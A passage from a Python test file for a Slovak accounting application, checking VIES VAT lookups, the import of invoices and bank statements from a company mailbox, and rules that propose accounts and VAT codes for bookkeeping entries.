    # 4. štát, ktorý názov a adresu nezverejňuje (Nemecko): platné číslo sa uloží, názov a adresa ostávajú z dokladu
    answer["v"] = {"isValid": True, "userError": "VALID", "name": "---", "address": "---", "requestDate": "2026-12-25T02:00:00.000Z"}
    V, d, p = read("DE123456789", name="Beispiel GmbH", street="Musterstr. 5", zip="10115", city="Berlin")
    assert (p[0]["name"], p[0]["street"], p[0]["city"], p[0]["country"], p[0]["vies_valid"]) == ("Beispiel GmbH", "Musterstr. 5", "Berlin", "DE", 1) and "nezverejňuje" in d["ai_note"]
    # 5. VIES číslo nepozná: partner z dokladu, upozornenie v poznámke
    answer["v"] = {"isValid": False, "userError": "INVALID", "name": "---", "address": "---"}
    V, d, p = read("CZ99999999", name="Neznámá s.r.o.")
    assert p[0]["name"] == "Neznámá s.r.o." and p[0]["vies_valid"] is None and "IČ DPH CZ99999999 VIES nepozná" in d["ai_note"] and "POZOR" in d["ai_note"]
    # 6. Slovensko a štát mimo EÚ: VIES sa pri čítaní nepýta (slovenský dodávateľ ide cez registre podľa IČO)
    n = len(asked)
    read("SK2020111222", name="Domáci s. r. o."); read("CHE123456789", name="Schweiz AG")
    assert len(asked) == n
    # 7. výpadok VIES: partner z dokladu bez poznámky, ďalších 10 minút sa čítanie VIES nepýta
    answer["v"] = OSError("timed out")
    V, d, p = read("FR12345678901", name="Exemple SARL")
    assert len(asked) == n + 1 and p[0]["name"] == "Exemple SARL" and p[0]["vies_valid"] is None and "VIES" not in d["ai_note"]
    read("FR98765432109", name="Autre SARL")
    assert len(asked) == n + 1
    # rozdelenie adresy z VIES: ulica, PSČ a obec podľa posledného riadku; čo sa rozdeliť nedá, ostáva celé
    ap = rg.address_parts
    assert ap(["Na Příkopě 1", "PRAHA 1 - NOVÉ MĚSTO", "110 00 PRAHA 1"], "CZ") == {"street": "Na Příkopě 1", "zip": "110 00", "city": "PRAHA 1 - NOVÉ MĚSTO, PRAHA 1"}
    assert ap(["UL. MARSZAŁKOWSKA 1", "00-950 WARSZAWA"], "PL") == {"street": "UL. MARSZAŁKOWSKA 1", "zip": "00-950", "city": "WARSZAWA"}
    assert ap(["KEIZERSGRACHT 1", "1015CJ AMSTERDAM"], "NL")["zip"] == "1015CJ" and ap(["Musterstr. 5, 10115 Berlin"], "DE") == {"street": "Musterstr. 5", "zip": "10115", "city": "Berlin"}
    assert ap(["DUBLIN 2"], "IE") == {"city": "DUBLIN 2"} and ap([], "DE") == {} and ap(["1134 BUDAPEST VÁCI ÚT 1."], "HU") == {"zip": "1134", "city": "BUDAPEST VÁCI ÚT 1."}


def _pdf(text="Faktura 2033001", password=None):
    """Malé PDF na skúšky pošty (jedna prázdna strana s poznámkou v metadátach, aby sa dva súbory líšili); password = PDF chránené heslom."""
    import io
    from pypdf import PdfWriter
    w = PdfWriter(); w.add_blank_page(width=300, height=200); w.add_metadata({"/Title": text + " " + "x" * 2100})
    if password:
        w.encrypt(password)
    buf = io.BytesIO(); w.write(buf)
    return buf.getvalue()


def test_documents_arrive_by_mail_to_the_company_address(monkeypatch):
    """Schránka IMAP, firma podľa IČO v adresáte (aj len v obálke, X-Original-To),
    známy odosielateľ prejde, neznámy sa zadrží a účtovník ho schváli, prevezme len tú správu alebo zahodí; výpis camt.053 len z účtu firmy;
    PDF chránené heslom čaká na heslo pri bankovom účte; tá istá správa sa nespracuje dvakrát; správy bez firmy od neznámych sa ignorujú;
    program zo schránky nič nemaže, len na pokyn správcu staršie spracované."""
    from app import db, mailbox
    from tests.fake_imap import FakeImap, message
    iban = "SK2111000000002900009999"
    cid = C.post("/api/v1/companies", json={"name": "Poštová s. r. o.", "ico": "55667781", "vat_payer": 0, "year": 2026, "iban": iban}).json()["id"]
    other = C.post("/api/v1/companies", json={"name": "Iná poštová s. r. o.", "ico": "55667792", "vat_payer": 0, "year": 2026}).json()["id"]
    M = f"/api/v1/c/{cid}/mailbox"
    camt = (ROOT / "sample" / "vypis_camt053_2026-11.xml").read_bytes()
    assert iban.encode() in camt
    srv = FakeImap().start()
    try:
        # bez nastavenia: karta to povie, beh sa odmietne, adresa firmy nie je
        assert C.get("/api/v1/mailbox").json()["configured"] is False and C.post("/api/v1/mailbox/fetch").status_code == 400
        assert C.get(M).json()["address"] is None
        for k, v in srv.env().items():
            monkeypatch.setenv(k, v)
        st = C.get("/api/v1/mailbox").json()
        assert st["configured"] and st["domains"] == ["prijem.test"] and "password" not in st and srv.password not in json.dumps(st)
        assert C.get(M).json()["address"] == "55667781@prijem.test"
        assert C.post(M + "/senders", json={"address": "nie je adresa"}).status_code == 400
        assert [s["address"] for s in C.post(M + "/senders", json={"address": "Fakturacia@Dodavatel.example.sk", "note": "faktúry za energie"}).json()] == ["fakturacia@dodavatel.example.sk"]
        assert [s["address"] for s in C.post(M + "/senders", json={"address": "@banka.test"}).json()] == ["@banka.test", "fakturacia@dodavatel.example.sk"]
        # 1. známy odosielateľ, firma len v obálke (skrytá kópia): PDF do schránky dokladov, výpis z účtu firmy ako návrh
        srv.add(message("Fakturácia <fakturacia@dodavatel.example.sk>", "odberatel@niekde.example.sk", "Faktúra 2033001", [("faktura-2033001.pdf", _pdf(), "application/pdf")], original_to="55667781@prijem.test"))
        srv.add(message("vypisy@banka.test", "doklady+55667781@prijem.test", "Výpis 11/2026", [("vypis.xml", camt, "application/xml"), ("logo.png", b"\x89PNG" + b"0" * 500, "image/png", True)]))
        # 2. neznámy odosielateľ pre známu firmu: zadrží sa
        srv.add(message("novy@dodavatel2.example.sk", "doklady55667781@prijem.test", "Faktúra od nového", [("fa-nova.pdf", _pdf("Nova 1"), "application/pdf")], message_id="<held-1@x>"))
        srv.add(message("spam@inde.test", "55667781@prijem.test", "Výhra", [("vyhra.pdf", _pdf("Vyhra"), "application/pdf")], message_id="<held-2@x>"))
        # 3. bez firmy alebo s neznámym kódom od neznámeho: ignoruje sa; výpis cudzieho účtu od známeho: správa prevzatá, súbor s chybou
        srv.add(message("ktosi@inde.test", "info@prijem.test", "Dobrý deň", [("x.pdf", _pdf("X"), "application/pdf")]))
        srv.add(message("ktosi@inde.test", "13572468@prijem.test", "Omyl", [("y.pdf", _pdf("Y"), "application/pdf")]))
        srv.add(message("vypisy@banka.test", "55667781@prijem.test", "Cudzí výpis", [("cudzi.xml", camt.replace(iban.encode(), b"SK8975000000000012345671"), "application/xml")]))
        # 4. PDF chránené heslom od banky: čaká na heslo
        srv.add(message("vypisy@banka.test", "55667781@prijem.test", "Výpis PDF", [("vypis-12.pdf", _pdf("Vypis 12", password="tajne-1234"), "application/pdf")], message_id="<locked@x>"))
        r = C.post("/api/v1/mailbox/fetch")
        assert r.status_code == 200, r.text
        r = r.json()
        assert (r["taken"], r["held"], r["ignored"], r["unassigned"], r["left"]) == (3, 3, 2, 0, 0) and r["docs"] == 2, r
        assert any("cudzi.xml" in p and "SK8975000000000012345671" in p for p in r["problems"])
        f = {k: len(v) for k, v in srv.folders.items()}
        assert f == {"INBOX": 0, "Spracovane": 3, "Zadrzane": 3, "Ine": 2}, f
        docs = C.get(f"/api/v1/c/{cid}/documents").json()
        pdf = next(d for d in docs if d["file_name"] == "faktura-2033001.pdf")
        bv = next(d for d in docs if d["kind"] == "BV")
        assert pdf["status"] == "inbox" and pdf["source"] == "mail" and bv["status"] == "proposed" and len(docs) == 2
        assert db.one("SELECT actor FROM audit WHERE obj='document' AND obj_id=? AND action='create'", (pdf["id"],))["actor"] == "pošta: fakturacia@dodavatel.example.sk"
        assert not C.get(f"/api/v1/c/{other}/documents").json()
        # tá istá správa druhý raz (Message-ID): nič nepribudne
        srv.add(message("Fakturácia <fakturacia@dodavatel.example.sk>", "odberatel@niekde.example.sk", "Faktúra 2033001", [("faktura-2033001.pdf", _pdf(), "application/pdf")], original_to="55667781@prijem.test"))
        r = C.post("/api/v1/mailbox/fetch").json()
        assert r["taken"] == r["docs"] == 0 and len(C.get(f"/api/v1/c/{cid}/documents").json()) == 2 and len(srv.folders["Spracovane"]) == 4
        # zadržané pri firme: tri správy; iná firma ich nevidí a nevie o nich rozhodnúť
        box = C.get(M).json()
        held = {m["subject"]: m for m in box["held"]}
        assert set(held) == {"Faktúra od nového", "Výhra", "Výpis PDF"} and held["Výpis PDF"]["reason"] == "password" and held["Výhra"]["reason"] == "sender"
        assert [m["subject"] for m in box["recent"]][:1] == ["Cudzí výpis"] and box["recent"][0]["files"][0]["error"]
        assert C.get(f"/api/v1/c/{other}/mailbox").json()["held"] == []
        assert C.post(f"/api/v1/c/{other}/mailbox/{held['Výhra']['id']}/release").status_code == 400
        assert next(x for x in C.get("/api/v1/overview").json() if x["id"] == cid)["mail_held"] == 3
        # schváliť odosielateľa: správa sa prevezme a adresa pribudne do zoznamu; ďalšia jeho správa už prejde sama
        r = C.post(M + f"/{held['Faktúra od nového']['id']}/release", json={"add_sender": True})
        assert r.status_code == 200 and r.json()["state"] == "taken" and r.json()["files"][0]["docs"], r.text
        assert "novy@dodavatel2.example.sk" in [s["address"] for s in C.get(M).json()["senders"]]
        srv.add(message("novy@dodavatel2.example.sk", "55667781@prijem.test", "Druhá faktúra", [("fa-nova-2.pdf", _pdf("Nova 2"), "application/pdf")]))
        assert C.post("/api/v1/mailbox/fetch").json()["taken"] == 1
        # zahodiť: do dokladov nejde nič, dvakrát to nejde
        assert C.post(M + f"/{held['Výhra']['id']}/discard").json() == {"ok": True} and C.post(M + f"/{held['Výhra']['id']}/discard").status_code == 400
        assert not any(d["file_name"] == "vyhra.pdf" for d in C.get(f"/api/v1/c/{cid}/documents").json())
        # heslo k výpisom: bez neho správa ostáva zadržaná, s ním sa prevezme odomknutá; heslo vidí len ten, kto smie účtovať
        assert C.post(M + f"/{held['Výpis PDF']['id']}/release").json()["reason"] == "password"
        assert C.post(f"/api/v1/c/{cid}/bank-accounts", json={"iban": iban, "account": "221", "statement_password": "tajne-1234"}).status_code == 200
        assert C.get(f"/api/v1/c/{cid}/bank-accounts").json()[0]["statement_password"] == "tajne-1234"
        r = C.post(M + f"/{held['Výpis PDF']['id']}/release").json()
        assert r["state"] == "taken" and r["files"][0]["docs"]
        did = r["files"][0]["docs"][0]["id"]
        from pypdf import PdfReader
        import io
        assert not PdfReader(io.BytesIO(C.get(f"/api/v1/c/{cid}/documents/{did}/file").content)).is_encrypted
        assert C.get(M).json()["held"] == [] and not list(mailbox.DIR.glob("*.eml"))
        # stav schránky a čistenie: len na pokyn, najmenej 7 dní, len spracované
        b = C.get("/api/v1/mailbox/box").json()
        assert b["processed"] == len(srv.folders["Spracovane"]) == 5 and b["quota_kb"] == 512000 and b["error"] is None
        srv.add(message("a@b.test", "x@prijem.test", "stará", message_id="<old@x>"), folder="Spracovane", days_old=120)
        assert C.post("/api/v1/mailbox/clean", json={"days": 3}).status_code == 400
        assert C.post("/api/v1/mailbox/clean", json={"days": 90}).json()["deleted"] == 1 and len(srv.folders["Spracovane"]) == 5 and len(srv.folders["Zadrzane"]) == 3
        # zlé heslo schránky: chyba ostane v stave, nič nespadne
        monkeypatch.setenv("DENNIK_INBOX_PASSWORD", "zle")
        assert C.post("/api/v1/mailbox/fetch").status_code == 400 and C.get("/api/v1/mailbox").json()["error"]
    finally:
        srv.stop()
        mailbox.STATE.update(error=None, last=None, result=None)


def test_mail_from_a_user_goes_to_his_company_and_unclear_mail_waits_unassigned(monkeypatch):
    """Pošta od používateľa: s kódom firmy, ku ktorej má prístup, prejde bez zoznamu; bez kódu ide do jeho jedinej firmy; správca (viac firiem) bez kódu
    = nezaradená správa, ktorú priradí; účtovník vidí len svoje nezaradené; klient dostane len adresu firmy a heslo k výpisom nevidí."""
    from app import db, mailbox
    from tests.fake_imap import FakeImap, message
    cid = C.post("/api/v1/companies", json={"name": "Pošta s používateľmi s. r. o.", "ico": "44556671", "vat_payer": 0, "year": 2026, "iban": "SK3112000000198742637541"}).json()["id"]
    noico = C.post("/api/v1/companies", json={"name": "Bez IČO o. z.", "vat_payer": 0, "year": 2026}).json()["id"]
    assert C.post(f"/api/v1/c/{cid}/bank-accounts", json={"iban": "SK3112000000198742637541", "account": "221", "statement_password": "heslo-banky"}).status_code == 200
    srv = FakeImap().start()
    try:
        for k, v in srv.env().items():
            monkeypatch.setenv(k, v)
        admin, s = _with_users({"accountant": cid, "owner": cid, "readonly": cid})
        ids = {u["login"]: u["id"] for u in admin.get("/api/v1/users").json()}
        for login, mail in (("spravca", "spravca@kancelaria.test"), ("u-accountant", "uctovnik@kancelaria.test"), ("u-owner", "majitel@klient.test"), ("u-readonly", "citatel@klient.test")):
            assert admin.patch(f"/api/v1/users/{ids[login]}", json={"email": mail}).status_code == 200
        assert admin.get(f"/api/v1/c/{noico}/mailbox").json()["address"] == f"f{noico}@prijem.test"
        pdf = lambda n: [(f"doklad-{n}.pdf", _pdf(f"Doklad {n}"), "application/pdf")]
        srv.add(message("majitel@klient.test", "44556671@prijem.test", "Bloky", pdf(1)))                       # klient s kódom svojej firmy
        srv.add(message("Uctovnik <uctovnik@kancelaria.test>", "doklady@prijem.test", "Bez kódu", pdf(2)))     # účtovník jednej firmy bez kódu
        srv.add(message("spravca@kancelaria.test", "doklady@prijem.test", "Kam to patrí", pdf(3)))             # správca bez kódu: nezaradená
        srv.add(message("citatel@klient.test", "44556671@prijem.test", "Len čítam", pdf(4)))                   # len na čítanie: zadrží sa
        srv.add(message("majitel@klient.test", f"f{noico}@prijem.test", "Do cudzej firmy", pdf(5)))            # klient do firmy, ku ktorej prístup nemá: zadrží sa tam
        srv.add(message("uctovnik@kancelaria.test", "00000001@prijem.test", "Preklep v IČO", pdf(6)))           # známy človek, neznámy kód: nezaradená
        for n in ("Dvojča A s. r. o.", "Dvojča B s. r. o."):                                                    # to isté IČO pri dvoch firmách: nezaradená, aj od cudzieho
            admin.post("/api/v1/companies", json={"name": n, "ico": "31313131", "vat_payer": 0, "year": 2026})
        srv.add(message("cudzi@inde.test", "31313131@prijem.test", "Dve firmy s jedným IČO", pdf(7)))
        r = admin.post("/api/v1/mailbox/fetch").json()
        assert (r["taken"], r["held"], r["unassigned"], r["ignored"]) == (2, 2, 3, 0), r
        assert [len(srv.folders[k]) for k in ("Spracovane", "Zadrzane", "Nezaradene")] == [2, 2, 3]
        assert sorted(d["file_name"] for d in admin.get(f"/api/v1/c/{cid}/documents").json()) == ["doklad-1.pdf", "doklad-2.pdf"]
        assert [m["subject"] for m in admin.get(f"/api/v1/c/{noico}/mailbox").json()["held"]] == ["Do cudzej firmy"]
        # nezaradené: správca obe, účtovník len svoju; klient ani čitateľ nič
        un = {m["subject"]: m["id"] for m in admin.get("/api/v1/mailbox").json()["unassigned"]}
        assert set(un) == {"Kam to patrí", "Preklep v IČO", "Dve firmy s jedným IČO"}
        twin = next(m for m in admin.get("/api/v1/mailbox").json()["unassigned"] if m["subject"] == "Dve firmy s jedným IČO")
        assert twin["reason"] == "ico_twice" and admin.post(f"/api/v1/mailbox/{twin['id']}/discard").json() == {"ok": True}
        assert [m["subject"] for m in s["accountant"].get("/api/v1/mailbox").json()["unassigned"]] == ["Preklep v IČO"]
        assert s["owner"].get("/api/v1/mailbox").status_code == 403 and s["readonly"].get("/api/v1/mailbox").status_code == 403
        assert s["accountant"].post(f"/api/v1/mailbox/{un['Kam to patrí']}/assign", json={"company_id": cid}).status_code == 404          # cudzia správa
        assert s["accountant"].post(f"/api/v1/mailbox/{un['Preklep v IČO']}/assign", json={"company_id": noico}).status_code == 403       # firma, kde neúčtuje
        r = s["accountant"].post(f"/api/v1/mailbox/{un['Preklep v IČO']}/assign", json={"company_id": cid})
        assert r.status_code == 200 and r.json()["state"] == "taken" and r.json()["company_id"] == cid, r.text
        assert admin.post(f"/api/v1/mailbox/{un['Kam to patrí']}/discard").json() == {"ok": True} and admin.get("/api/v1/mailbox").json()["unassigned"] == []
        # klient: len adresa firmy; zoznam odosielateľov, zadržané správy ani heslo k výpisom nie
        assert s["owner"].get(f"/api/v1/c/{cid}/mailbox").json() == {"address": "44556671@prijem.test"}
        assert s["owner"].post(f"/api/v1/c/{cid}/mailbox/senders", json={"address": "x@y.example.sk"}).status_code == 403
        for who in ("owner", "readonly"):
            b = s[who].get(f"/api/v1/c/{cid}/bank-accounts").json()[0]
            assert "statement_password" not in b and b["has_statement_password"] is True
        assert s["accountant"].get(f"/api/v1/c/{cid}/bank-accounts").json()[0]["statement_password"] == "heslo-banky"
        held = s["accountant"].get(f"/api/v1/c/{cid}/mailbox").json()
        assert [m["subject"] for m in held["held"]] == ["Len čítam"] and "uctovnik@kancelaria.test" in held["users"] and "citatel@klient.test" not in held["users"]
        assert s["readonly"].post(f"/api/v1/c/{cid}/mailbox/{held['held'][0]['id']}/release").status_code == 403
        assert s["readonly"].get(f"/api/v1/c/{cid}/mailbox").json() == {"address": "44556671@prijem.test"}
        # ranný súhrn: zadržané pri firme a nezaradené sú dôvod aj riadok
        from app import digest
        t = digest.build("Správca", [{"id": cid, "name": "Pošta s používateľmi s. r. o.", "mail_new": [{"sender": "citatel@klient.test", "subject": "Len čítam"}], "mail_held": 1}], "", post={"unassigned": 2, "unassigned_new": 1, "error": "timed out"})
        assert t and "citatel@klient.test" in t[1] and "zadržané 1, nezaradené 2" in t[1] and "timed out" in t[1]
        assert digest.build("Správca", [{"id": cid, "name": "X", "mail_held": 1}], "") is None          # staré zadržané samy e-mail nespustia
    finally:
        srv.stop()
        _no_users()
        for f in mailbox.DIR.glob("*.eml"):
            f.unlink()
        db.run("DELETE FROM mail_in"); db.commit()
        mailbox.STATE.update(error=None, last=None, result=None)


def test_proposal_rules_of_the_office_and_the_company_decide_between_history_and_keywords():
    """Pravidlá návrhu: vzor alebo partner dá účet, kód DPH, nedaňový podiel, text a stredisko; pravidlo firmy má
    prednosť pred pravidlom kancelárie, história partnera pred oboma; rozsah sumy delí drobný majetok od karty majetku; pohostenie ide celou sumou
    bez odpočtu; pravidlá kancelárie mení len správca; zmazané východiskové pravidlo sa po štarte nevráti."""
    from app import ai, db, rules
    cid = C.post("/api/v1/companies", json={"name": "Pravidlová s. r. o.", "ico": "70707070", "ic_dph": "SK2020707070", "vat_payer": 1, "year": 2026}).json()["id"]
    non = C.post("/api/v1/companies", json={"name": "Pravidlová neplatiteľ s. r. o.", "vat_payer": 0, "year": 2026}).json()["id"]
    V = f"/api/v1/c/{cid}"
    office = C.get(V + "/rules").json()["office"]
    assert len(office) == len(rules.SEED) == 27 and office[0]["seed"] == "S08" and C.get(V + "/rules").json()["company"] == []
    def line(text, base, rate=23, kind="FP", company=cid, sup=None, partner_id=None):
        doc = {"kind": kind, "partner_id": partner_id, "text": text, "total": round(base * (1 + rate / 100), 2), "meta": {"lines": [{"name": text, "base": base, "rate": rate}], "supplier": sup or {}}}
        pr = ai.propose(company, doc, use_model=False)
        return pr["lines"][0], pr["note"]
    # pravidlá kancelárie: účet podľa vzoru, bez diakritiky, hviezdička je koniec slova
    ln, note = line("NAJOMNE za kancelariu 12/2026", 500)
    assert (ln["account"], ln["vat_code"], ln["pp"]) == ("518", "N23", 0) and "pravidlo kancelárie „Nájomné“ (518)" in note and "po zaplatení" in note
    assert line("Diaľničná známka 365 dní", 90)[0]["account"] == "518" and line("Kolok na výpis z registra", 5, 0)[0]["account"] == "538"
    assert line("Poistenie PZP Škoda", 240, 0)[0]["account"] == "548" and line("Prenájom parkovacieho miesta", 50)[0]["account"] == "518"
    assert line("Vodafone paušál", 30)[1].count("pravidlo") == 0                  # voda je celé slovo: Vodafone nie je energia
    # rozsah sumy: do 1 700 eur spotreba, nad hranicu obstaranie majetku; softvér do a nad 2 400 eur
    assert [line("Notebook Lenovo ThinkPad", b)[0]["account"] for b in (900, 1700, 1700.01, 2100)] == ["501", "501", "042", "042"]
    assert [line("Licencia softvér ročná", b)[0]["account"] for b in (2400, 2400.01)] == ["518", "041"] and "karta majetku" not in line("Licencia softvér", 100)[1]
    assert "založ kartu majetku" in line("Notebook Lenovo", 2100)[1]
    assert line("Notebook Lenovo", 1500, company=non)[0]["account"] == "042" and line("Notebook Lenovo", 1300, company=non)[0]["account"] == "501"     # neplatiteľ: vstupná cena s daňou
    # pohostenie: N0 celou sumou (základ aj daň), celé nedaňové
    ln, note = line("Občerstvenie na rokovanie", 100)
    assert (ln["account"], ln["vat_code"], ln["base"], ln["vat"], ln["pp"], ln["dppo_note"]) == ("513", "N0", 123.0, None, 123.0, rules.REPRE), ln
    ln, _ = line("Občerstvenie na rokovanie", 100, company=non)
    assert (ln["account"], ln["vat_code"], ln["base"], ln["pp"]) == ("513", None, 123.0, 123.0)
    assert line("Pokuta za oneskorené podanie", 60, 0)[0]["pp"] == 60 and line("Zmluvná pokuta podľa čl. 5", 60, 0)[0]["account"] == "544"
    assert line("Predaj tovaru podľa objednávky", 300, kind="FV")[0]["account"] == "604" and line("Služby za 12/2026", 300, kind="FV")[0]["account"] == "602"
    # pravidlo firmy: prednosť pred kanceláriou, analytika, stredisko, vlastný text; pravidlo podľa partnera
    assert C.post(V + "/rules", json={"pattern": "nájom*", "account": "518.100"}).status_code == 400              # analytiku firma ešte nemá
    C.post(V + "/accounts", json={"number": "518.100", "name": "Nájomné kancelária"})
    cen = db.insert("centers", {"company_id": cid, "code": "BA", "name": "Bratislava", "kind": "stredisko"}); db.commit()
    r = C.post(V + "/rules", json={"name": "Nájom kancelárie", "pattern": "Nájom*, prenájom*", "account": "518.100", "center_id": cen, "text": "Nájomné kancelária", "note": "zmluva do 2028"})
    assert r.status_code == 200 and r.json()["company_id"] == cid and r.json()["pattern"] == "Nájom*, prenájom*", r.text
    ln, note = line("Nájomné za kanceláriu 12/2026", 500)
    assert (ln["account"], ln["center_id"], ln["text"]) == ("518.100", cen, "Nájomné kancelária") and "pravidlo firmy „Nájom kancelárie“" in note and "zmluva do 2028" in note
    assert line("Nájomné za kanceláriu", 500, company=non)[0]["account"] == "518"                                   # iná firma: len pravidlá kancelárie
    p = C.post(V + "/rules", json={"partner": "sk 2020 111 222", "account": "502"}).json()
    assert p["partner"] == "SK2020111222" and p["name"] == "SK2020111222"
    assert line("Faktúra za služby", 80, sup={"ic_dph": "SK2020111222"})[0]["account"] == "502" and line("Faktúra za služby", 80, sup={"ic_dph": "SK2020111223"})[0]["account"] == "518"
    t = C.post(V + "/rules/try", json={"text": "nájomné sklad", "amount": "10"}).json()["rule"]
    assert t["scope"] == "firma" and t["account"] == "518.100" and C.post(V + "/rules/try", json={"text": "nič také"}).json()["rule"] is None
    # text ide vždy pred partnerom: pokuta alebo občerstvenie od dodávateľa s vlastným pravidlom nejde na jeho účet
    sup = {"ic_dph": "SK2020111222"}
    assert [line(x, 80, 0, sup=sup)[0]["account"] for x in ("Pokuta za omeškanie dodávky", "Občerstvenie na poradu", "Poistenie zásielky", "Dodávka podľa zmluvy")] == ["545", "513", "548", "502"]
    assert [r["group"] for r in rules.for_company(cid)] == ["text"] * 28 + ["partner"] and rules.for_company(cid)[0]["scope"] == "firma" and rules.for_company(cid)[1]["scope"] == "kancelária"
    assert [x.get("partner") for x in rules.for_model(rules.for_company(cid), "FP")][-1] == "SK2020111222"                    # model dostane to isté poradie
    # partner bez IČO a IČ DPH: pravidlo podľa slov z názvu (zápis ako vzor), aj v skúške na obrazovke
    assert C.post(V + "/rules", json={"partner_name": " , ", "account": "518"}).status_code == 400
    pn = C.post(V + "/rules", json={"partner_name": "OpenAI*, Slack Technologies", "account": "518.100"}).json()
    assert pn["partner_name"] == "OpenAI*, Slack Technologies" and pn["name"] == "OpenAI*, Slack Technologies" and pn["pattern"] is None and pn["partner"] is None
    named = lambda n, text="Invoice 12/2026": line(text, 20, 0, sup={"name": n})[0]["account"]
    assert [named("OpenAI, L.L.C."), named("OPENAI OPCO LLC"), named("Slack Technologies Limited"), named("Slackline s. r. o."), named("Technologies Ltd")] == ["518.100", "518.100", "518.100", "518", "518"]
    assert named("OpenAI, L.L.C.", "Late payment penalty - pokuta") == "545"                                                   # aj tu rozhoduje najprv text
    assert C.post(V + "/rules/try", json={"text": "Invoice", "ico": "openai ireland"}).json()["rule"]["id"] == pn["id"] and C.post(V + "/rules/try", json={"text": "Invoice", "ico": "Open AI"}).json()["rule"] is None
    assert C.delete(V + f"/rules/{pn['id']}").status_code == 200
    # zúžené východiskové vzory: služby a veci s podobným slovom už pravidlo nechytí, to pravé áno
    acct = lambda text, base=100: line(text, base)[0]["account"]
    assert [acct(x) for x in ("Tlačiarenské služby - letáky", "Počítačové spracovanie miezd", "Čistiace služby 12/2026", "Festival Voda a víno - vstupenky")] == ["518"] * 4
    assert "pravidlo" not in line("Prepravná doska 80 x 120", 40)[1] and "pravidlo" not in line("Počítačové spracovanie miezd", 100)[1]
    assert [acct(x) for x in ("Tlačiareň HP LaserJet", "Počítač Dell OptiPlex", "Čistiace prostriedky", "Prepravné", "Preprava tovaru Bratislava - Košice", "Vodné a stočné 11/2026")] == ["501", "501", "501", "518", "518", "502"]
    # nabíjanie elektromobilu na 502; kredit do telefónu ani nabíjačka to nie sú
    assert acct("Nabíjanie elektromobilu AC 22 kW") == "502" and acct("Dobíjanie auta - verejná stanica") == "502" and "pravidlo kancelárie „Nabíjanie elektromobilu“" in line("Nabíjanie 35 kWh", 15)[1]
    assert acct("Dobíjanie kreditu") != "502" and acct("Nabíjačka USB-C") != "502"
    # východiskové pravidlo so starým vzorom dostane pri štarte nový; vzor, ktorý niekto zmenil, ostáva
    s7 = next(x for x in office if x["seed"] == "S07"); new7 = s7["pattern"]
    db.run("UPDATE proposal_rules SET pattern=? WHERE id=?", (rules.SEED_WAS["S07"], s7["id"])); rules.seed(); db.commit()
    assert db.one("SELECT pattern FROM proposal_rules WHERE id=?", (s7["id"],))["pattern"] == new7 and "čistiac* prostriedk*" in new7
    db.run("UPDATE proposal_rules SET pattern='moje, slová' WHERE id=?", (s7["id"],)); rules.seed(); db.commit()
    assert db.one("SELECT pattern FROM proposal_rules WHERE id=?", (s7["id"],))["pattern"] == "moje, slová"
    db.run("UPDATE proposal_rules SET pattern=? WHERE id=?", (new7, s7["id"])); db.commit()
    # poradie: šípka posúva len v skupine (so vzorom textu, alebo len podľa partnera); vypnuté pravidlo neplatí, zmazané tiež nie
    ids = [x["id"] for x in C.get(V + "/rules").json()["company"]]
    assert C.post(V + f"/rules/{ids[1]}/move", json={"up": True}).status_code == 200 and [x["id"] for x in C.get(V + "/rules").json()["company"]] == ids      # partner nepreskočí text
    t2 = C.post(V + "/rules", json={"pattern": "skusobneslovo", "account": "511"}).json()["id"]
    assert C.post(V + f"/rules/{t2}/move", json={"up": True}).status_code == 200 and [x["id"] for x in C.get(V + "/rules").json()["company"]] == [t2, ids[1], ids[0]]
    assert C.delete(V + f"/rules/{t2}").status_code == 200
    assert C.put(V + f"/rules/{ids[0]}", json={"active": 0}).json()["active"] == 0 and line("Nájomné za kanceláriu", 500)[0]["account"] == "518"
    assert C.put(V + f"/rules/{ids[0]}", json={"active": 1, "amount_from": "600", "amount_to": "100"}).status_code == 400
    assert C.put(V + f"/rules/{ids[0]}", json={"active": 1, "vat_code": "XX99"}).status_code == 400 and C.put(V + f"/rules/{ids[0]}", json={"active": 1, "pp_pct": 120}).status_code == 400
    assert C.put(V + f"/rules/{ids[0]}", json={"active": 1}).json()["active"] == 1
    assert C.post(V + "/rules", json={"account": "518"}).status_code == 400 and C.post(V + "/rules", json={"pattern": "x", "account": "51"}).status_code == 400
    # história partnera má prednosť: pravidlo je potom len nápoveď na kontrolu
    pid = C.post(V + "/partners", json={"name": "Prenajímateľ s históriou, s. r. o.", "ico": "70707071"}).json()["id"]
    d = C.post(V + "/documents", json={"kind": "FP", "partner_id": pid, "ext_number": "H1", "date_issue": "2026-03-01", "post": True, "lines": [{"account": "511", "base": 100, "vat_code": "N23"}]})
    assert d.status_code == 200 and d.json()["status"] == "posted", d.text
    ln, note = line("Oprava strechy", 100, partner_id=pid)
    assert ln["account"] == "511" and "rovnako ako" in note
    ln, note = line("Nájomné za kanceláriu", 100, partner_id=pid)
    assert ln["account"] == "518.100" and "skontrolovať" in note
    # pravidlo len podľa partnera pred jeho vlastnou históriou v programe ustúpi: zvyk zo starých kníh neprebije to, ako sa partner účtuje teraz
    hp = C.post(V + "/rules", json={"partner": "70707071", "account": "502"}).json()["id"]
    ln, note = line("Oprava strechy", 100, partner_id=pid)
    assert ln["account"] == "511" and "rovnako ako" in note and "skontrolovať" not in note
    assert C.delete(V + f"/rules/{hp}").status_code == 200
    # pravidlá kancelárie: len správca; trojmiestny účet; zmazané východiskové pravidlo sa nevracia
    try:
        admin, s = _with_users({"accountant": cid, "readonly": cid, "owner": cid})
        acc = s["accountant"]
        assert acc.post(V + "/rules", json={"scope": "office", "pattern": "skúška", "account": "518"}).status_code == 403
        assert acc.put(V + f"/rules/{office[3]['id']}", json={"account": "511"}).status_code == 403 and acc.delete(V + f"/rules/{office[3]['id']}").status_code == 403
        assert acc.post(V + "/rules", json={"pattern": "upratovan*", "account": "518"}).status_code == 200 and acc.get(V + "/rules").status_code == 200
        assert s["readonly"].get(V + "/rules").status_code == 200 and s["readonly"].post(V + "/rules", json={"pattern": "x", "account": "518"}).status_code == 403
        assert s["owner"].get(V + "/rules").status_code == 403
        assert admin.post(V + "/rules", json={"scope": "office", "pattern": "upratovan*", "account": "518.100"}).status_code == 400
        o = admin.post(V + "/rules", json={"scope": "office", "name": "Upratovanie", "pattern": "upratovan*, čisten*", "account": "518"})
        assert o.status_code == 200 and o.json()["company_id"] is None
        other = f"/api/v1/c/{non}"
        assert admin.put(other + f"/rules/{ids[0]}", json={"account": "518"}).status_code == 404                     # pravidlo inej firmy
        assert admin.delete(V + f"/rules/{o.json()['id']}").json() == {"ok": True}
    finally:
        _no_users()
    seeded = next(x for x in office if x["seed"] == "S23")
